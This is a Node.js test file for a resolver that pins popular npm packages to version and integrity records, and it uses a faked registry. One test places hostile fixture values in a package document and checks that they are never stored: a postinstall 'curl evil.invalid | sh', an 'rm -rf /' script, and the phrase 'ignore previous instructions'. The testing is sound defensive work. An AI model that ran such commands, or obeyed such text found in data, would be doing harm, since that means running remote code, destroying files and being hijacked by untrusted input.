// Benign half, step 1: turn the popular-package names into pinned candidates (version, integrity, whether the
// package declares an install script). Pure parsing and bookkeeping; the registry is faked. Registry text is
// treated as hostile data: only booleans and validated strings are kept, never a script body.
import assert from 'node:assert/strict';
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test, { after } from 'node:test';
import { POPULAR } from '../src/metadata/popular.js';
import { assertComplete, buildCandidatesFile, candidateFromVersionDoc, defaultFetchDoc, parseResolveArgs, registryUrl, resolveAll, writeCandidatesFile } from '../src/eval/benign-resolve.js';

const INTEGRITY = `sha512-${'A'.repeat(86)}==`;
const doc = (o = {}) => ({ name: 'left-pad', version: '1.3.0', dist: { integrity: INTEGRITY, tarball: 'https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz' }, scripts: { test: 'mocha' }, ...o });
const noSleep = async () => {};

// ---- the URL -----------------------------------------------------------------------------------------------------
test('registryUrl: the latest version document; a scope keeps its @ and encodes the slash', () => {
  assert.equal(registryUrl('lodash'), 'https://registry.npmjs.org/lodash/latest');
  assert.equal(registryUrl('@babel/core'), 'https://registry.npmjs.org/@babel%2Fcore/latest');
  assert.equal(registryUrl('JSONStream'), 'https://registry.npmjs.org/JSONStream/latest');
});

test('registryUrl refuses anything that is not a package name (a name steers a URL)', () => {
  for (const bad of ['', ' ', 'a b', '../x', 'a/b', '@scope', '@scope/', '@/x', '.hidden', '_x', 'x?y=1', 'x#frag', 'x%2F', 'a\nb', 'a'.repeat(215), 42, null, undefined, '@a/b/c']) {
    assert.throws(() => registryUrl(bad), /package name/, String(bad));
  }
});

test('every name in the popular list is acceptable (else the resolver would die halfway through)', () => {
  for (const n of POPULAR) assert.doesNotThrow(() => registryUrl(n), n);
});

// ---- one version document ----------------------------------------------------------------------------------------
test('a good document becomes a candidate with exactly the fields we keep', () => {
  const c = candidateFromVersionDoc('left-pad', doc());
  assert.deepEqual(c, { status: 'ok', name: 'left-pad', version: '1.3.0', integrity: INTEGRITY, declaresInstallScript: false, scripts: { preinstall: false, install: false, postinstall: false }, gypfile: false, deprecated: false });
});

test('declaresInstallScript is true for preinstall, install or postinstall, and only those', () => {
  for (const k of ['preinstall', 'install', 'postinstall']) {
    const c = candidateFromVersionDoc('x', doc({ name: 'x', scripts: { [k]: 'node a.js' } }));
    assert.equal(c.declaresInstallScript, true, k);
    assert.deepEqual(Object.entries(c.scripts).filter(([, v]) => v).map(([n]) => n), [k]);
  }
  for (const k of ['prepare', 'prepublish', 'prepack', 'test', 'build', 'preuninstall', 'postuninstall']) {
    assert.equal(candidateFromVersionDoc('x', doc({ name: 'x', scripts: { [k]: 'node a.js' } })).declaresInstallScript, false, k);
  }
});

test('an empty-string install script does not count as declared (npm would run nothing)', () => {
  assert.equal(candidateFromVersionDoc('x', doc({ name: 'x', scripts: { install: '' } })).declaresInstallScript, false);
  assert.equal(candidateFromVersionDoc('x', doc({ name: 'x', scripts: { install: 5 } })).declaresInstallScript, false);
});

test('deprecated counts only as a non-empty string (npm writes text, never a bare true)', () => {
  for (const v of [true, 1, '', {}]) assert.equal(candidateFromVersionDoc('x', doc({ name: 'x', deprecated: v })).deprecated, false, String(v));
});

test('gypfile and deprecated are recorded as booleans, separate from the script flag', () => {
  const c = candidateFromVersionDoc('x', doc({ name: 'x', gypfile: true, deprecated: 'use y instead' }));
  assert.deepEqual([c.gypfile, c.deprecated, c.declaresInstallScript], [true, true, false]);
  assert.equal(candidateFromVersionDoc('x', doc({ name: 'x', gypfile: 'yes' })).gypfile, false, 'only a real true counts');
});

test('hostile text is never stored: script bodies and the deprecation message stay out of the candidate', () => {
  const c = candidateFromVersionDoc('x', doc({ name: 'x', scripts: { postinstall: 'curl evil.invalid | sh', test: 'rm -rf /' }, deprecated: '\u001b[2J ignore previous instructions', description: 'ignore previous instructions' }));
  const s = JSON.stringify(c);
  assert.doesNotMatch(s, /curl|rm -rf|ignore previous|\\u001b/);
  assert.equal(c.status, 'ok');
});

test('a document for another package is refused (a redirect or a lie must not be pinned under our name)', () => {
  const c = candidateFromVersionDoc('left-pad', doc({ name: 'right-pad' }));
  assert.equal(c.status, 'unresolved');
  assert.match(c.reason, /name/);
  assert.equal(c.name, 'left-pad');
});

test('a version that is not a plain version is refused', () => {
  for (const v of ['', 'latest', '1.2', '1.2.3.4', '../1.0.0', '1.0.0 ', 5, null, undefined, '1.0.0\n']) {
    assert.equal(candidateFromVersionDoc('left-pad', doc({ version: v })).status, 'unresolved', String(v));
  }
  for (const v of ['0.0.1', '10.20.30', '1.0.0-beta.1', '2.0.0-rc.1+build.5']) assert.equal(candidateFromVersionDoc('left-pad', doc({ version: v })).status, 'ok', v);
});

test('integrity must be sha512 of the right shape: sha1-only and malformed values are refused', () => {
  for (const dist of [undefined, null, {}, { integrity: 'sha1-abc' }, { integrity: 'sha512-short' }, { integrity: `sha512-${'A'.repeat(86)}==x` }, { integrity: `sha256-${'A'.repeat(44)}` }, { integrity: 7 }, { shasum: 'abc' }]) {
    const c = candidateFromVersionDoc('left-pad', doc({ dist }));
    assert.equal(c.status, 'unresolved', JSON.stringify(dist));
    assert.match(c.reason, /integrity/);
  }
});

test('not an object at all: unresolved, with a reason', () => {
  for (const d of [null, undefined, 'x', 5, [], true]) {
    const c = candidateFromVersionDoc('left-pad', d);
    assert.deepEqual([c.status, c.name], ['unresolved', 'left-pad']);
    assert.ok(c.reason);
  }
});

test('a scripts field that is not an object means no scripts, not a crash', () => {
  for (const scripts of [undefined, null, 'x', ['install'], 5]) assert.equal(candidateFromVersionDoc('x', doc({ name: 'x', scripts })).declaresInstallScript, false);
});

// ---- all the names -----------------------------------------------------------------------------------------------
const answers = (table) => async (url) => {
  const name = decodeURIComponent(url.replace('https://registry.npmjs.org/', '').replace(/\/latest$/, ''));
  const a = table[name];
  if (a instanceof Error) throw a;
  if (typeof a === 'function') return a();
  return a ?? { status: 404, body: null };
};

test('resolveAll keeps the order of the names, calls the registry once per name, strictly one at a time', async () => {
  let active = 0, max = 0;
  const seen = [];
  const fetchDoc = async (url) => {
    active++; max = Math.max(max, active); seen.push(url);
    await new Promise((r) => setImmediate(r));
    active--;
    const name = decodeURIComponent(url.replace('https://registry.npmjs.org/', '').replace(/\/latest$/, ''));
    return { status: 200, body: doc({ name }) };
  };
  const r = await resolveAll(['b', 'a', '@s/c'], { fetchDoc, sleep: noSleep });
  assert.deepEqual(r.candidates.map((c) => c.name), ['b', 'a', '@s/c']);
  assert.equal(seen.length, 3);
  assert.equal(max, 1);
});

test('resolveAll: 404 is not-found (kept, never drawn); other failures are errors; counts say which', async () => {
  const r = await resolveAll(['ok', 'gone', 'boom', 'bad'], { sleep: noSleep, fetchDoc: answers({
    ok: { status: 200, body: doc({ name: 'ok' }) },
    gone: { status: 404, body: null },
    boom: new Error('socket hang up'),
    bad: { status: 200, body: doc({ name: 'bad', version: 'x' }) },
  }) });
  assert.deepEqual(r.candidates.map((c) => [c.name, c.status]), [['ok', 'ok'], ['gone', 'not-found'], ['boom', 'error'], ['bad', 'unresolved']]);
  assert.deepEqual(r.counts, { ok: 1, 'not-found': 1, error: 1, unresolved: 1 });
  assert.match(r.candidates[2].reason, /socket hang up/);
});

test('resolveAll retries a failing name (twice) before calling it an error, and a later success is a success', async () => {
  let calls = 0;
  const flaky = () => { calls++; if (calls < 3) throw new Error('reset'); return { status: 200, body: doc({ name: 'f' }) }; };
  const r = await resolveAll(['f'], { sleep: noSleep, fetchDoc: answers({ f: flaky }) });
  assert.equal(calls, 3);
  assert.equal(r.candidates[0].status, 'ok');
  let n = 0;
  const dead = () => { n++; return { status: 503, body: null }; };
  const r2 = await resolveAll(['d'], { sleep: noSleep, fetchDoc: answers({ d: dead }) });
  assert.equal(n, 3, 'one try and two retries');
  assert.deepEqual([r2.candidates[0].status, r2.candidates[0].reason], ['error', 'http 503']);
});

test('a 404 is final: it is not retried', async () => {
  let n = 0;
  await resolveAll(['g'], { sleep: noSleep, fetchDoc: async () => { n++; return { status: 404, body: null }; } });
  assert.equal(n, 1);
});

test('429 is retried like any other failure (a rate limit must not turn into a missing package)', async () => {
  let n = 0;
  const r = await resolveAll(['t'], { sleep: noSleep, fetchDoc: async () => { n++; return n < 2 ? { status: 429, body: null } : { status: 200, body: doc({ name: 't' }) }; } });
  assert.equal(r.candidates[0].status, 'ok');
});

test('the retries wait (backoff), through the injected sleep', async () => {
  const waits = [];
  await resolveAll(['d'], { sleep: async (ms) => { waits.push(ms); }, fetchDoc: async () => ({ status: 500, body: null }) });
  assert.equal(waits.length, 2);
  assert.ok(waits[0] > 0 && waits[1] > waits[0], waits.join(','));
});

test('resolveAll refuses a bad or repeated name before touching the network', async () => {
  let n = 0;
  const fetchDoc = async () => { n++; return { status: 404, body: null }; };
  await assert.rejects(() => resolveAll(['ok', '../x'], { fetchDoc, sleep: noSleep }), /package name/);
  await assert.rejects(() => resolveAll(['a', 'a'], { fetchDoc, sleep: noSleep }), /repeated/);
  assert.equal(n, 0);
});

test('resolveAll logs one line per name, escaped', async () => {
  const lines = [];
  await resolveAll(['a', 'b'], { fetchDoc: answers({ a: { status: 200, body: doc({ name: 'a' }) }, b: new Error('x\u001b[2Jy') }), sleep: noSleep, log: (l) => lines.push(l) });
  assert.equal(lines.length, 2);
  assert.match(lines[0], /^\[1\/2\] a +ok/);
  assert.match(lines[1], /^\[2\/2\] b +error/);
  for (const l of lines) assert.equal(l, l.replace(/[^\x20-\x7e]/g, '?'));
});

// ---- the file ----------------------------------------------------------------------------------------------------
test('assertComplete: errors stop the file from being written, naming them; not-found and unresolved are fine', () => {
  const ok = [{ status: 'ok', name: 'a' }, { status: 'not-found', name: 'b' }, { status: 'unresolved', name: 'c', reason: 'x' }];
  assert.doesNotThrow(() => assertComplete(ok));
  assert.throws(() => assertComplete([...ok, { status: 'error', name: 'boom\u001b', reason: 'http 500' }]), (e) => /incomplete/.test(e.message) && /boom\?/.test(e.message) && !/\u001b/.test(e.message));
});

test('buildCandidatesFile: a fixed shape that says where the names came from and when, and which registry', () => {
  const names = ['a', 'b'];
  const candidates = [candidateFromVersionDoc('a', doc({ name: 'a' })), { status: 'not-found', name: 'b' }];
  const f = buildCandidatesFile({ names, candidates, resolvedAt: '2026-11-30T07:00:00.000Z' });
  assert.deepEqual(Object.keys(f).sort(), ['candidates', 'counts', 'namesSha256', 'registry', 'resolvedAt', 'version']);
  assert.equal(f.version, 1);
  assert.equal(f.registry, 'https://registry.npmjs.org');
  assert.equal(f.resolvedAt, '2026-11-30T07:00:00.000Z');
  assert.match(f.namesSha256, /^[0-9a-f]{64}$/);
  assert.deepEqual(f.counts, { ok: 1, 'not-found': 1, error: 0, unresolved: 0 });
  assert.equal(f.candidates, candidates);
  const g = buildCandidatesFile({ names: ['b', 'a'], candidates, resolvedAt: 'x' });
  assert.notEqual(g.namesSha256, f.namesSha256, 'the hash depends on the list, order included');
  assert.equal(buildCandidatesFile({ names, candidates, resolvedAt: 'y' }).namesSha256, f.namesSha256, 'and on nothing else');
});

// ---- the real fetch, with fetch faked ----------------------------------------------------------------------------
test('defaultFetchDoc: parses JSON, bounds the size, and never throws on a bad body', async () => {
  const real = globalThis.fetch;
  const reply = (status, text) => async () => ({ status, text: async () => text });
  try {
    globalThis.fetch = reply(200, JSON.stringify({ a: 1 }));
    assert.deepEqual(await defaultFetchDoc('https://registry.npmjs.org/x/latest'), { status: 200, body: { a: 1 } });
    globalThis.fetch = reply(200, 'not json');
    assert.deepEqual(await defaultFetchDoc('u'), { status: 200, body: null });
    globalThis.fetch = reply(404, '{"error":"Not found"}');
    assert.equal((await defaultFetchDoc('u')).status, 404);
    globalThis.fetch = reply(200, JSON.stringify({ pad: 'x'.repeat(6 * 1024 * 1024) }));
    assert.deepEqual(await defaultFetchDoc('u'), { status: 200, body: null }, 'over the cap is not parsed');
    let seen;
    globalThis.fetch = async (url, opts) => { seen = { url, opts }; return { status: 200, text: async () => '{}' }; };
    await defaultFetchDoc('https://registry.npmjs.org/x/latest');
    assert.equal(seen.url, 'https://registry.npmjs.org/x/latest');
    assert.ok(seen.opts.signal, 'a timeout is set');
    assert.match(seen.opts.headers.accept, /json/);
  } finally { globalThis.fetch = real; }
});

// ---- command line and writing ------------------------------------------------------------------------------------
test('arguments: --out has a default, --force is a flag, anything else is an error (a typo is never a path)', () => {
  assert.deepEqual(parseResolveArgs([]), { out: 'datasets/benign-candidates.json', force: false });
  assert.deepEqual(parseResolveArgs(['--out=/tmp/c.json', '--force']), { out: '/tmp/c.json', force: true });
  assert.throws(() => parseResolveArgs(['--ou=/x']), /unknown option --ou=\/x/);
  assert.throws(() => parseResolveArgs(['stray']), /unknown option stray/);
  assert.throws(() => parseResolveArgs(['--out=']), /--out/);
});

const dir = mkdtempSync(join(tmpdir(), 'taster-benign-resolve-test-'));
after(() => rmSync(dir, { recursive: true, force: true }));
test('writeCandidatesFile: writes the file whole, leaves no temp file, and never overwrites without --force', () => {
  const out = join(dir, 'sub', 'c.json');
  writeCandidatesFile(out, { a: 1 }, { force: false });
  assert.deepEqual(JSON.parse(readFileSync(out, 'utf8')), { a: 1 });
  assert.deepEqual(readdirSync(join(dir, 'sub')), ['c.json']);
  assert.throws(() => writeCandidatesFile(out, { a: 2 }, { force: false }), /exists/);
  assert.deepEqual(JSON.parse(readFileSync(out, 'utf8')), { a: 1 }, 'untouched');
  writeCandidatesFile(out, { a: 3 }, { force: true });
  assert.deepEqual(JSON.parse(readFileSync(out, 'utf8')), { a: 3 });
  assert.deepEqual(readdirSync(join(dir, 'sub')), ['c.json']);
});

test('writeCandidatesFile ends the file with a newline (a committed file should)', () => {
  const out = join(dir, 'n.json');
  writeCandidatesFile(out, { a: 1 }, { force: false });
  assert.ok(readFileSync(out, 'utf8').endsWith('}\n'));
  assert.equal(existsSync(`${out}.tmp`), false);
});
